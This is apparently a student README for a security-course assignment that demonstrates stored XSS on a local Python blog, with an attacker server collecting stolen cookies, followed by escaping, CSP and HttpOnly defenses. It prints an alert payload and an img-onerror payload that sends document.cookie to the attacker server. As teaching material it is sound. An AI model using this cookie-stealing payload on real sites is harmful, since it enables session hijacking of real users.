# Security Homework 8 — Assignment 1: Stored XSS on a blog

Course: הנדסת אבטחה · Lecture deck `sec_N4`, **slides 88–89 and 94**.

This folder is the **blog XSS assignment** (assignment 1), separate from the
bank/CSRF assignment (assignment 2, delivered in `security-hw8/` + PR #2).

Two tiny Python servers, standard library only — no framework, no database
(comments and stolen cookies are stored in JSON files, per slide 94):

| File | Role | Port |
|------|------|------|
| `blog_server.py` | **The blog** — "first server". Shows a cat post and a comment form. In vulnerable mode it renders comments unescaped → **stored XSS**. | 8080 |
| `eval_server.py` | **The attacker / "eval" server** — "second server". Injects a stealing comment into the blog, collects stolen session cookies, and serves the **cookie monster** image. | 8081 |

The demo maps 1:1 to the deck:

- **Slide 88** — "See that you can inject an alert script." → payload #1.
- **Slide 89** — "a comment with an image … on image load hijack the session
  cookie and display the cookie monster photo. The eval server shows the stolen
  cookie on its index page." → payload #2 + the EvalCorp control panel.
- **Slides 63–70** — the defenses: output-encoding/sanitizing, CSP, HttpOnly.

---

## How to run (for the video)

No dependencies — just Python 3.

### 1. The blog (vulnerable by default)

```bash
cd security-hw8-blog
python3 blog_server.py            # http://localhost:8080
```

### 2. The attacker / eval server

```bash
python3 eval_server.py            # http://localhost:8081
```

That's it. Open `http://localhost:8080/` for the blog and
`http://localhost:8081/` for the attacker's control panel.

---

## The attack (vulnerable mode)

1. Open the blog `http://localhost:8080/`. Note the **session cookie** shown at
   the bottom of the page — in vulnerable mode it is a normal cookie, so
   JavaScript can read it with `document.cookie`.

2. **Proof it executes (slide 88).** In the comment box paste:

   ```
   <img src=x onerror="alert('XSS on the blog')">
   ```

   Submit, reload — the `alert` pops. You just injected and ran JavaScript on
   the blog. This is *stored* XSS: it is saved and runs for **everyone** who
   later views the page.

3. **Steal the session (slide 89).** On the attacker panel
   `http://localhost:8081/` click **"inject the stealing comment into the
   blog"** (or paste payload #2 into the comment box yourself):

   ```
   <img src=x onerror="this.onerror=null;this.src='http://localhost:8081/steal?c='+encodeURIComponent(document.cookie)">
   ```

4. Open / reload the blog **as the victim**. The planted comment reads the
   victim's cookie and sends it to the attacker; the image that loads back is
   the **cookie monster**. Refresh the attacker panel
   `http://localhost:8081/` — the victim's **session cookie is listed there**.
   A cookie pasted into the attacker's own browser hijacks the victim's session.

---

## The defense (slides 63–70)

Restart the blog with defenses on:

```bash
SECURE=1 python3 blog_server.py
```

Reload the blog with the same stored payloads. Nothing runs, nothing is stolen.
Three layers, exactly as in the deck:

1. **Output-encoding / sanitizing (slides 64–66).** Comments are HTML-escaped
   (`<` → `&lt;`, etc.), so an injected `<img …>` is shown as **inert text**,
   never as live markup. This is the primary fix.
2. **Content-Security-Policy (slides 63, 69–70).** A `script-src 'none'` CSP
   header blocks inline scripts and inline event handlers (`onerror`), so even
   an unescaped handler would not fire — defense in depth.
3. **HttpOnly cookie (slide 63).** In secure mode the session cookie is
   `HttpOnly`, so `document.cookie` cannot read it **even if** script runs.
   This neutralizes the *theft* specifically.

---

## Reset between takes

Delete the generated state files to start clean:

```bash
rm -f comments.json stolen.json
```

(Both are git-ignored.)

## Files

```
security-hw8-blog/
├── README.md         ← this file
├── VIDEO_SCRIPT.md   ← Hebrew narration script
├── blog_server.py    ← the vulnerable blog (first server)
└── eval_server.py    ← the attacker / eval server (second server)
```
